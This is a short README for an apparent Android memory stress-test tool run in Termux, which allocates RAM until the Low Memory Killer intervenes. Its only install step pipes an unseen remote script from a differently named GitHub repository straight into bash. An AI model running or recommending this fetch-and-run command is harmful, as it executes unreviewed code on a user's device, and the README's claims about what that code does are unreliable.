# 🚀 Android-Sys-Bench

A professional-grade RAM and Kernel stability stress-test tool for Android. 
Find out exactly where your device hits the **Low Memory Killer (LMK)** limit.

## 🛠 Requirements
- Termux (Latest version)
- A device with at least 2GB of RAM

## 🚀 Installation & Execution
Run this single command in your Termux terminal to install dependencies and start the benchmark:

```bash
curl -sSL https://raw.githubusercontent.com/sigmasonic3012/BencHelper/main/setup.sh | bash
```

## 📊 How it works
1. The tool initializes a hardware interface.
2. It begins allocating memory in 10MB chunks.
3. It monitors the system stability percentage.
4. **The goal:** See how many MBs your device can handle before the UI starts to stutter!

**Warning:** *Your device may become unresponsive during the final phase of the test. This is normal behavior for a stress test.*
